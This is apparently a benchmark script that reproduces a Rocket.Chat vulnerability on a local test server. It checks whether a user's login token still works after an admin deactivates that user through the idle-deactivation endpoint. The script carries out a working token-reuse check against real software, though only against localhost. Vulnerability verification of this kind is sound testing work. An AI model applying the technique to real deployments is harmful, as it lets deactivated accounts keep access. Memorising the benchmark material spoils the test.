#!/usr/bin/env python3
"""Manual reproduction of Rocket.Chat CVE-2026-45757 (login token not revoked on idle deactivation).

Pure HTTP (no WebSocket). Standalone httpx, no revobench import. Flow:
  admin logs in -> creates a subject in a dedicated role -> subject logs in (gets a login token)
  -> subject reads /api/v1/me (200) -> admin calls users.deactivateIdle scoped to that role, so
  ONLY the subject is deactivated -> subject re-reads /api/v1/me with the SAME old token.

Vulnerable 7.13.7: the old token still works (200). Fixed 7.13.8: it is rejected (401).
Passwords come from env (REVOBENCH_PW_RC_ADMIN, REVOBENCH_PW_RAHUL); never printed.
"""

import argparse
import os
import secrets
import sys

import httpx

BASE = "http://localhost:3000"


def pw(var: str) -> str:
    v = os.environ.get(var)
    if not v:
        sys.exit(f"set {var}")
    return v


def login(client: httpx.Client, user: str, password: str) -> tuple[str, str]:
    r = client.post("/api/v1/login", json={"user": user, "password": password})
    r.raise_for_status()
    d = r.json()["data"]
    return d["authToken"], d["userId"]


def hdr(token: str, uid: str) -> dict:
    return {"X-Auth-Token": token, "X-User-Id": uid}


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--label", default="rocketchat")
    args = ap.parse_args()

    # The built-in "user" role; the bootstrap admin has "admin" (not "user"), so a role-scoped
    # deactivateIdle hits the subject but leaves the admin able to verify afterwards.
    role = "user"
    subject = f"subj_{secrets.token_hex(4)}"   # unique per run (repeatable)
    subj_pw = pw("REVOBENCH_PW_RAHUL")

    with httpx.Client(base_url=BASE, timeout=30, trust_env=False) as c:
        admin_tok, admin_uid = login(c, "admin", pw("REVOBENCH_PW_RC_ADMIN"))
        A = hdr(admin_tok, admin_uid)

        r = c.post("/api/v1/users.create", headers=A, json={
            "username": subject, "email": f"{subject}@example.com", "name": subject,
            "password": subj_pw, "roles": ["user"], "verified": True,
            "requirePasswordChange": False,
        })
        if not r.json().get("success"):
            print("users.create failed:", r.text[:300]); return 1

        subj_tok, subj_uid = login(c, subject, subj_pw)
        before = c.get("/api/v1/me", headers=hdr(subj_tok, subj_uid)).status_code
        print(f"subject /me before deactivation = {before} (expect 200)")

        di = c.post("/api/v1/users.deactivateIdle", headers=A, json={"daysIdle": 0, "role": role})
        print(f"users.deactivateIdle -> {di.status_code} {di.text[:160]}")

        info = c.get("/api/v1/users.info", headers=A, params={"userId": subj_uid}).json()
        active = info.get("user", {}).get("active")
        print(f"subject active after deactivateIdle = {active} (expect False)")

        after = c.get("/api/v1/me", headers=hdr(subj_tok, subj_uid)).status_code
        print(f"\n== {args.label} ==")
        print(f"subject old login token after deactivation: GET /api/v1/me -> {after}")
        if active is not False:
            print("INCONCLUSIVE: deactivateIdle did not deactivate the subject (adjust daysIdle)")
            return 2
        if after == 200:
            print("=> VULNERABLE (login token survived deactivation)")
        elif after == 401:
            print("=> fixed/not-reproduced (token rejected after deactivation)")
        else:
            print(f"=> INCONCLUSIVE (unexpected status {after})")
    return 0


if __name__ == "__main__":
    sys.exit(main())
